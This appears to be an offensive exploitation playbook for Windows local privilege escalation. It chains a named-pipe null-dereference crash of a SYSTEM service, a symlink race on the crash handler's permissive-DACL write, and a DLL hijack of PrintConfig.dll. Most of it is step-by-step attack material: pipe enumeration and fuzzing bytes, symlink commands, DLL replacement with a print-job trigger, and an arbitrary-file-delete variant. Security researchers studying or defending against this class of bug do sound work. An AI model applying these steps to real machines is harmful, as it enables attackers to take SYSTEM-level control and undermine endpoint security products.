# Named Pipe Null Dereference to LPE via Crash Handler Symlink Race

Endpoint security products + privileged agents use named pipes for IPC. Null pointer deref via malformed IPC crashes SYSTEM process. Crash handler writes permissive DACL to predictable path in user-writable dir → std user places symlink before crash handler runs → DACL write redirected to arb file → DLL hijack → SYSTEM code exec.

Chains 3 primitives: named pipe crash trigger, privileged DACL write redirection, DLL hijack.

## Indicators

1. SYSTEM process uses named pipe w/o input validation — std user connects, sends malformed data, crashes priv process
2. Crash handler writes to user-writable dir (`C:\ProgramData\<vendor>\...`)
3. Crash handler sets permissive DACLs (Everyone: R/W) on output files at user-influenced paths
4. Predictable output filenames (process name, PID, timestamp)

## Exploitation

### 1. Enumerate Named Pipes + SYSTEM-Level Owners

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | ForEach-Object { $_ }

Get-Process | ForEach-Object {
    $p = $_
    try { $owner = (Get-WmiObject Win32_Process -Filter "ProcessId=$($p.Id)").GetOwner() } catch {}
    [PSCustomObject]@{ PID = $p.Id; Name = $p.Name; Owner = "$($owner.Domain)\$($owner.User)" }
} | Where-Object { $_.Owner -match "SYSTEM" }
```

### 2. Fuzz Named Pipe Input to Trigger Null Deref

Using IO Ninja or custom pipe server:
1. Create named pipe server on target product's pipe name (SYSTEM service connects to it for IPC)
2. Open product's GUI component → triggers client connection from SYSTEM process
3. Echo back first 16 bytes received, repeated multiple times (or send truncated/zeroed input)
4. Observe SYSTEM-level service crash w/ null pointer deref

```powershell
# ProcMon filter during crash trigger:
# Process Name contains "crashhandler" OR "reporter" OR "<vendor>"
# Operation is "WriteFile" OR "SetSecurityFile"
```

### 3. Identify Crash Handler Output Path + Filename

```powershell
Get-ChildItem "C:\ProgramData\" -Recurse -ErrorAction SilentlyContinue |
    Where-Object { $_.LastWriteTime -gt (Get-Date).AddMinutes(-2) }

icacls "C:\ProgramData\<vendor>\crash\<predictable_filename>"
# Vulnerable: Everyone:(R,W) or BUILTIN\Users:(F)
```

### 4. Place Symlink Before Crash

```powershell
# Redirect predictable crash output filename to PrintConfig.dll
# PrintConfig.dll loaded on demand by print spooler, triggerable by any user
$target = "C:\Windows\System32\spool\Drivers\x64\3\PrintConfig.dll"
CreateSymlink.exe "C:\ProgramData\<vendor>\crash\<predictable_filename>" $target
```

### 5. Trigger Crash Again to Apply Permissive DACL to Target

```cmd
icacls C:\Windows\System32\spool\Drivers\x64\3\PrintConfig.dll
:: Vulnerable: PrintConfig.dll Everyone:(F)
```

### 6. Modify DLL + Trigger Load as SYSTEM

```cmd
:: Replace PrintConfig.dll (now writable) with malicious DLL
:: Trigger load via print job
rundll32.exe /p /d "Microsoft Print To PDF" /n "" /o "" /f ""
:: svchost.exe (print spooler) loads PrintConfig.dll as SYSTEM
```

### Bonus: Arbitrary File Delete Primitive

```
1. Crash dialog dismissed or timeout expires
2. Crash handler deletes dump file as SYSTEM
3. Pre-place symlink at dump file path pointing to any file
4. Deletion occurs on symlink target → arb file delete as SYSTEM

Chains: delete protected config recreated w/ weak perms, delete service binary → plant replacement
```

## Pipe Fuzzing Session

```
[Client → Server] 16 bytes initial handshake:
  01 00 00 00 2c 00 00 00 00 00 00 00 00 00 00 00

[Server → Client] Echo 3 times:
  01 00 00 00 2c 00 00 00 00 00 00 00 00 00 00 00
  (repeated)

Result: SYSTEM-level service crashes w/ null pointer deref
Event ID 1000: Faulting application <service.exe>, exception code 0xc0000005
```

## Validation

**CONFIRM:** Non-exploited crash → `icacls` confirms crash handler writes permissive perms to predictable filename in user-writable dir. ProcMon confirms `SetSecurityFile` called on path by SYSTEM.

**EXPLOIT:** Place symlink targeting `PrintConfig.dll`. Crash again. `icacls PrintConfig.dll` → Everyone:(F).

**POC:** Overwrite `PrintConfig.dll` w/ malicious DLL writing `whoami /all` to `C:\Windows\Temp\poc.txt` on load. Trigger print job. Read `poc.txt` → `NT AUTHORITY\SYSTEM`.

## Key Takeaways

- Custom crash handlers in security software = rich attack surface — check where they write, DACLs they set, whether they run as SYSTEM
- Any priv file write/delete to user-writable dir w/ predictable filenames = exploitable via symlinks
- Named pipe IPC w/o input validation = low-priv crash trigger for priv process (dangerous when pipe client = SYSTEM)
- `C:\Windows\System32\spool\Drivers\x64\3\PrintConfig.dll` = reliable SYSTEM DLL hijack target — loaded on demand by spooler, triggerable by any user
- Null deref alone = local DoS; real impact = chaining w/ crash handler's priv file ops; assess crash trigger + crash handler behavior independently
